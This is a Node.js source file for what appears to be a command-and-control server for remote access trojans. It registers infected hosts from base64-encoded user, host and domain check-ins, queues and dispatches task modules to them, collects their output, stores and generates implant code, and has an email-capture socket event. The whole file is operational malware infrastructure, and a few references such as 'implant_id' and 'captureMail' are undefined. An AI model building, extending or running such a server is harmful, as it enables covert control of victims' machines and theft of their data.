import fs from "fs"
import stream from "stream"
import path from 'path'
const __dirname = path.resolve()
import Fastify from 'fastify'
import fastify_oas from 'fastify-oas'
import fastify_cookie from 'fastify-cookie'
import fastify_io from 'fastify-socket.io'
const fastify = Fastify({
  logger: false,
  bodyLimit: 19922944
})

//just for development
import fastify_cors from 'fastify-cors'
fastify.register(fastify_cors, {
  origin: '*'
})

//add a wildcard type handler for all unsupported types
fastify.addContentTypeParser('*', function (req, payload, done) {
  var data = ''
  payload.on('data', chunk => { data += chunk })
  payload.on('end', () => {
    done(null, data)
  })
})

fastify.register(fastify_io, {
  "cors": {
    "origin": "*"
  }
})
fastify.register(fastify_cookie)

//expose socket.io as a global so we can use it in the task handlers etc.
global.io = async function (event_name, event_data) {
  fastify.io.emit(event_name, event_data)
}

// Import Swagger Options
import swagger from './swagger.js'

// Register Swagger
//New Open API Standard
fastify.register(fastify_oas, swagger)

//database setup
import Database from 'better-sqlite3'
global.db = new Database('./db/nest.db', { verbose: console.log })

//create stations table
let station_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS stations (
    id TEXT PRIMARY KEY,
    name TEXT,
    language TEXT,
    code TEXT
  )
`)
station_setup.run()

//create implants table
let implant_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS implants (
    id TEXT PRIMARY KEY,
    notes TEXT,
    code TEXT,
    language TEXT,
    task_type TEXT
  )
`)
implant_setup.run()

//creat rats table
let rat_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS rats (
    id TEXT PRIMARY KEY,
    imp_id TEXT,
    domain TEXT,
    host TEXT,
    user TEXT,
    first_seen INTEGER,
    last_seen INTEGER
  )
`)
rat_setup.run()

//create tasks table
let task_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS tasks (
    id TEXT PRIMARY KEY,
    rat_id TEXT,
    module_id TEXT,
    task_handler TEXT,
    parameters TEXT,
    output TEXT,
    scheduled_at INTEGER,
    retrieved_at INTEGER,
    completed_at INTEGER
  )
`)
task_setup.run()

//set up modules table
let modules_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS modules (
    id TEXT PRIMARY KEY,
    title TEXT,
    task_type TEXT,
    task_handler TEXT,
    description TEXT,
    parameters TEXT,
    author TEXT
  )`)
modules_setup.run()

//set up components table
let components_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS components (
    id TEXT PRIMARY KEY,
    language TEXT,
    title TEXT,
    description TEXT,
    author TEXT,
    parameters TEXT,
    component_type TEXT,
    component_handler TEXT
  )`)
components_setup.run()

// Load modules
const load_modules = async () => {
  //list folders in the modules folder
  let modules_dir = path.join(__dirname, 'modules')
  let task_types = fs.readdirSync(modules_dir)
  for (const task_type of task_types) {
    let task_type_dir = path.join(modules_dir, task_type)
    //list subfolders in the task type folder
    let task_type_modules = fs.readdirSync(task_type_dir)
    for (const module of task_type_modules) {
      let module_dir = path.join(task_type_dir, module)
      //import the module manifest
      let manifest_path = path.join(module_dir, 'manifest.js')
      let task_hander_path = path.join(module_dir, 'TaskHandler.js')
      console.log(`${manifest_path}`)
      let { manifest } = await import(manifest_path)
      console.log(manifest)
      //check if the module is already in the database
      let module_check = db.prepare(`SELECT * FROM modules WHERE task_handler = $task_handler`)
      let module_check_result = module_check.get({ task_handler: task_hander_path })
      if (!module_check_result) {
        let module_id = Math.random().toString(36).slice(2).substring(0, 6)
        //add the module to the database
        let module_insert = db.prepare(`
        INSERT INTO modules 
          (id, title, task_type, task_handler, description, parameters, author) 
        VALUES 
          ($id, $title, $task_type, $task_handler, $description, $parameters, $author)
      `)
        module_insert.run({
          id: module_id,
          title: manifest.title,
          task_type: manifest.task_type,
          task_handler: task_hander_path,
          description: manifest.description,
          parameters: JSON.stringify(manifest.parameters),
          author: manifest.author
        })
      }
    }
  }
}

//Load components
const load_components = async () => {
  //list folders in the components folder
  let components_dir = path.join(__dirname, 'components')
  let languages = fs.readdirSync(components_dir)
  for (const language of languages) {
    let language_dir = path.join(components_dir, language)
    //list subfolders in the language folder
    let component_types = fs.readdirSync(language_dir)
    for (const component_type of component_types) {
      let component_type_dir = path.join(language_dir, component_type)
      //list subfolders in the component type folder
      let components = fs.readdirSync(component_type_dir)
      for (const component of components) {
        let component_dir = path.join(component_type_dir, component)
        //import the component manifest
        let manifest_path = path.join(component_dir, 'manifest.js')
        console.log(`${manifest_path}`)
        let { manifest } = await import(manifest_path)
        console.log(manifest)
        let component_handler_path = path.join(component_dir, 'ComponentHandler.js')
        //check if the component is already in the database
        let component_check = db.prepare(`SELECT * FROM components WHERE component_handler = $component_handler`)
        let component_check_result = component_check.get({ component_handler: component_handler_path })
        if (!component_check_result) {
          let component_id = Math.random().toString(36).slice(2).substring(0, 6)
          //add the component to the database
          let component_insert = db.prepare(`
          INSERT INTO components
            (id, language, title, description, author, parameters, component_type, component_handler)
          VALUES
            ($id, $language, $title, $description, $author, $parameters, $component_type, $component_handler) 
        `)
          component_insert.run({
            id: component_id,
            language: language,
            title: manifest.title,
            description: manifest.description,
            author: manifest.author,
            parameters: JSON.stringify(manifest.parameters),
            component_type: component_type,
            component_handler: component_handler_path
          })
        }
      }
    }
  }
}

//load modules on startup
load_modules()

//load components on startup
load_components()

//Create object to store active implant handlers
global.active_implant_handlers = {}

//API route to add a new station
fastify.route({
  method: 'POST',
  url: '/api/station/save',
  schema: {
    body: {
      type: 'object',
      properties: {
        name: { type: 'string' },
        language: { type: 'string' },
        code: { type: 'string' },
      }
    }
  },
  handler: async (request, reply) => {
    let { name, language, code } = request.body
    let station_id = Math.random().toString(36).slice(2).substring(0, 6)
    let station_insert = db.prepare(`
      INSERT INTO stations
        (id, name, language, code)
      VALUES
        ($id, $name, $language, $code)
    `)
    station_insert.run({id: station_id, name: name, language: language, code: code})
    reply.send({
      success: true,
      message: 'Station added successfully',
      station_id: station_id
    })
  }
})

//API route to list stations
fastify.route({
  method: 'GET',
  url: '/api/stations',
  handler: async (request, reply) => {
    let stations = db.prepare(`SELECT * FROM stations`).all()
    reply.send(stations)
  } 
})

fastify.route({
  method: ['GET'],
  url: '/api/rats',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'array'
      }
    }
  },
  handler: async function (req, reply) {
    //Get a list of active RATs that have been seen in the last 15 minutes
    let rats = db.prepare(`SELECT * FROM rats WHERE last_seen > ?`).all(Date.now() - 15 * 60 * 1000)  //15 minutes
    reply.type('application/json').send(rats)
  }
})

//API route to get info for a rat by id
fastify.route({
  method: ['GET'],
  url: '/api/rats/:rat_id/info',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get info for a rat by id',
    tags: ['Rat'],
    summary: 'get info for a rat by id',
    params: {
      type: 'object',
      properties: {
        rat_id: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    //Get the rat info
    let rat_info = await db.prepare(`SELECT rats.domain, rats.first_seen, rats.host, rats.user, implants.task_type, implants.notes FROM rats INNER JOIN implants ON implants.id = rats.imp_id WHERE rats.id = ?`).get(req.params.rat_id)
    console.log(rat_info)
    reply.type('text/plaintext').send(JSON.stringify(rat_info))
  }
})

fastify.route({
  method: ['GET'],
  url: '/api/rats/:rat_info/get_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let rat_info = Buffer.from(req.params.rat_info, 'base64').toString('utf8')
    let [rat_id, imp_id, user, host, domain] = [...rat_info.split(':')]
    console.log(rat_id)
    //Check if rat already exists
    let rat_check = db.prepare(`SELECT * FROM rats WHERE id = $rat_id`)
    let rat_check_result = rat_check.get({ rat_id })
    if (rat_check_result) {
      //Update last seen
      let rat_update = db.prepare(`UPDATE rats SET last_seen = $last_seen WHERE id = $rat_id`)
      fastify.io.emit('rat_update', { id: rat_id, last_seen: Date.now() })
      rat_update.run({ rat_id, last_seen: Date.now() })
      //Check if the rat has a task waiting
      let get_current_task = db.prepare(`SELECT id, task_handler, parameters FROM tasks WHERE completed_at=0 AND rat_id=$rat_id`)
      let current_task = get_current_task.get({ rat_id: rat_id })
      if (current_task != undefined) {
        let task_id = current_task.id
        console.log(current_task)
        current_task.rat_id = rat_id;
        //update task to retrieved
        let task_update = db.prepare(`UPDATE tasks SET retrieved_at = $retrieved_at WHERE id = $task_id`)
        task_update.run({ task_id: task_id, retrieved_at: Date.now() })
        //Pass execution to task handler
        let { TaskHandler } = await import(current_task.task_handler)
        active_implant_handlers[task_id] = new TaskHandler(current_task)
        active_implant_handlers[task_id].getTask(req, reply)
      } else {
        reply.type('text/plain').send('')
      }
    } else {
      //Create new rat in the DB
      let new_rat = db.prepare(`INSERT INTO rats (id, imp_id, domain, host, user, first_seen, last_seen) VALUES ($rat_id, $imp_id, $domain, $host, $user, $first_seen, $last_seen)`)
      let first_seen = new Date().getTime()
      let last_seen = first_seen
      new_rat.run({ rat_id, imp_id, domain, host, user, first_seen, last_seen })
      //emit new_rat event
      fastify.io.emit('new_rat', { id: rat_id, imp_id: imp_id, domain: domain, host: host, user: user, first_seen: first_seen, last_seen: last_seen })
      reply.type('text/plain').send('')
    }
  }
})

//API route to get all tasks for a given rat
fastify.route({
  method: ['GET'],
  url: '/api/rats/:rat_id/tasks',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of all tasks for a given rat',
    tags: ['Task', 'Rat'],
    summary: 'get a list of all tasks for a given rat',
    response: {
      200: {
        description: 'Successful response',
        type: 'array'
      }
    }
  },
  handler: async function (req, reply) {
    let rat_id = req.params.rat_id
    let tasks = db.prepare(`SELECT * FROM tasks WHERE rat_id = $rat_id`).all({ rat_id: rat_id })
    reply.type('application/json').send(tasks)
  }
})

fastify.route({
  method: ['POST'],
  url: '/api/rats/:rat_id/add_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Add a task for a RAT',
    tags: ['Rat', 'Task'],
    summary: 'schedule a task for a RAT',
    body: {
      type: 'object',
      properties: {
        module_id: { type: 'string' },
        parameters: { type: 'object' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = Math.random().toString(36).slice(2).substring(0, 6)
    let rat_id = req.params.rat_id;
    let new_task = req.body
    //Get module task_handler by module id from the db
    let get_task_handler = db.prepare(`SELECT task_handler FROM modules WHERE id = $module_id`)
    let task_handler = get_task_handler.get({ module_id: new_task.module_id })
    console.log(task_handler.task_handler)
    let add_task = db.prepare(`
      INSERT INTO tasks (id, rat_id, module_id, task_handler, parameters, scheduled_at, retrieved_at, completed_at) 
      VALUES ($id, $rat_id, $module_id, $task_handler, $parameters, $scheduled_at, $retrieved_at, $completed_at)
  `)
    add_task.run({
      id: task_id,
      rat_id: rat_id,
      module_id: 'stub',
      task_handler: task_handler.task_handler,
      parameters: JSON.stringify(new_task.parameters),
      scheduled_at: Date.now(),
      retrieved_at: 0,
      completed_at: 0
    })
    reply.type('text/plain').send(JSON.stringify({ 'id': task_id }))
  }
})

fastify.route({
  method: ['POST'],
  url: '/api/tasks/:task_id/task_io',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Send a task output to the server, and potentially send additional data',
    tags: ['Task'],
    summary: 'Maintain IO for an active Task',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = req.params.task_id;
    let task_handler = active_implant_handlers[task_id]
    if (task_handler) {
      task_handler.taskIO(req, reply)
    }
    else {
      reply.type('text/plain').send('')
    }
  }
})

//API route to search modules
fastify.route({
  method: ['GET'],
  url: '/api/search/modules',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of modules by task type, description, and title',
    tags: ['Module'],
    summary: 'get a list of modules by task type, description, and title',
    querystring: {
      type: 'object',
      properties: {
        task_type: { type: 'string' },
        description: { type: 'string' },
        title: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'array',
        items: {
          type: 'object',
          properties: {
            title: { type: 'string' },
            task_hander_path: { type: 'string' },
            manifest_path: { type: 'string' }
          }
        }
      }
    }
  },
  handler: async function (req, reply) {
    let task_type = req.query.task_type || ''
    let description = req.query.description || ''
    let title = req.query.title || ''
    console.log(task_type)
    let get_modules = db.prepare(`SELECT id, task_type, title, description FROM modules WHERE task_type LIKE $task_type AND description LIKE $description AND title LIKE $title`)
    let modules = get_modules.all({ task_type: `%${task_type}%`, description: `%${description}%`, title: `%${title}%` })
    reply.type('application/json').send(JSON.stringify(modules))
  }
})

//API route to get a module by id
fastify.route({
  method: ['GET'],
  url: '/api/modules/:module_id',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a module by id',
    tags: ['Module'],
    summary: 'get a module by id',
    params: {
      type: 'object',
      properties: {
        module_id: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'object',
        properties: {
          title: { type: 'string' },
          description: { type: 'string' },
          author: { type: 'string' },
          parameters: { type: 'string' }
        }
      }
    }
  },
  handler: async function (req, reply) {
    let module_id = req.params.module_id
    let get_module = db.prepare(`SELECT id, title, description, author, parameters FROM modules WHERE id = $module_id`)
    let module = get_module.get({ module_id: module_id })
    reply.type('application/json').send(JSON.stringify(module))
  }
})

//API route to search components
fastify.route({
  method: ['GET'],

  url: '/api/search/components',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of components by language, component type, description, and title',
    tags: ['Component'],
    summary: 'get a list of components by language, component type, description, and title',
    querystring: {
      type: 'object',
      properties: {
        language: { type: 'string' },
        component_type: { type: 'string' },
        description: { type: 'string' },
        title: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'array',
        items: {
          type: 'object',
          properties: {
            title: { type: 'string' },
            id: { type: 'string' },
            description: { type: 'string' }
          }
        }
      }
    }
  },
  handler: async function (req, reply) {
    let language = req.query.language || ''
    let component_type = req.query.component_type || ''
    let description = req.query.description || ''
    let title = req.query.title || ''
    let get_components = db.prepare(`SELECT id, title, description FROM components WHERE language LIKE $language AND component_type = $component_type AND description LIKE $description AND title LIKE $title`)
    let components = get_components.all({ language: `%${language}%`, component_type: `${component_type}`, description: `%${description}%`, title: `%${title}%` })
    reply.type('application/json').send(JSON.stringify(components))
  }
})

//API route to get a component by id
fastify.route({
  method: ['GET'],
  url: '/api/components/:component_id',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a component by id',
    tags: ['Component'],
    summary: 'get a component by id',
    params: {
      type: 'object',
      properties: {
        component_id: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'object',
        properties: {
          title: { type: 'string' },
          description: { type: 'string' },
          author: { type: 'string' },
          parameters: { type: 'string' }
        }
      }
    }
  },
  handler: async function (req, reply) {
    let component_id = req.params.component_id
    let get_component = db.prepare(`SELECT id, title, description, author, parameters FROM components WHERE id = $component_id`)
    let component = get_component.get({ component_id: component_id })
    reply.type('application/json').send(JSON.stringify(component))
  }
})

//API route to generate a component based on a component id and supplied parameters
fastify.route({
  method: ['POST'],
  url: '/api/components/:component_id/generate',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Generate a component based on a component id and supplied parameters',
    tags: ['Component'],
    summary: 'generate a component based on a component id and supplied parameters',
    params: {
      type: 'object',
      properties: {
        parameters: { type: 'object' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }

    }
  },
  handler: async function (req, reply) {
    let component_id = req.params.component_id
    let parameters = req.body
    let get_component = db.prepare(`SELECT * FROM components WHERE id = $component_id`)
    let component = get_component.get({ component_id: component_id })
    component.parameters = parameters
    let { ComponentHandler } = await import(component.component_handler)
    let component_handler = new ComponentHandler(component)
    component_handler.generateComponent(req, reply)
  }
})

//API route to save an implant to the db
fastify.route({
  method: ['POST'],
  url: '/api/implant/save',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Save an implant to the db',
    tags: ['Implant'],
    summary: 'save an implant to the db',
    body: {
      type: 'object',
      properties: {
        id: { type: 'string' },
        notes: { type: 'string' },
        code: { type: 'string' },
        language: { type: 'string' },
        task_type: { type: 'string' },
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    //add implant to db
    let add_implant = db.prepare(`INSERT INTO implants (id, notes, code, language, task_type) VALUES ($id, $notes, $code, $language, $task_type)`)
    add_implant.run({ id: req.body.id, notes: req.body.notes, code: req.body.code, language: req.body.language, task_type: req.body.task_type })
    reply.type('application/json').send(JSON.stringify({ id: implant_id }))
  }
})

//API route to search implants
fastify.route({
  method: ['GET'],
  url: '/api/search/implants',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of implants by language, task type, and notes',
    tags: ['Implant'],
    summary: 'get a list of implants by language, task type, and notes',
    querystring: {
      type: 'object',
      properties: {
        language: { type: 'string' },
        task_type: { type: 'string' },
        notes: { type: 'string' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'array',
        items: {
          type: 'object'
        }
      }
    }
  },
  handler: async function (req, reply) {
    let language = req.query.language || ''
    let task_type = req.query.task_type || ''
    let notes = req.query.notes || ''
    let get_implants = db.prepare(`SELECT id, notes, language, task_type FROM implants WHERE language LIKE $language AND task_type LIKE $task_type AND notes LIKE $notes`)
    let implants = get_implants.all({ language: `%${language}%`, task_type: `%${task_type}%`, notes: `%${notes}%` })
    reply.type('application/json').send(JSON.stringify(implants))
  }
})

//API route to reload modules without restarting the server
fastify.route({
  method: ['PUT'],
  url: '/api/reload_modules',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Reload modules without restarting the server',
    tags: ['Module'],
    summary: 'reload modules without restarting the server',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    load_modules()
    reply.type('text/plain').send('reloaded modules')
  }
})

fastify.ready(function (err) {
  if (err) throw err
  fastify.io.on('connect', function (socket) {
    console.log('Socket connected!', socket.id)
    socket.on("capture_email", function (data) {
      console.log("capturing email")
      captureMail(fastify.io)
      fastify.io.emit("capture_started", {})
    })
  })
})

// Run the server!
const start = async () => {
  fastify.listen(1337, (err) => {
    if (err) {
      fastify.log.error(err)
      process.exit(1)
    }
    console.log(`server listening on ${fastify.server.address().port}`)
  })
}
start()
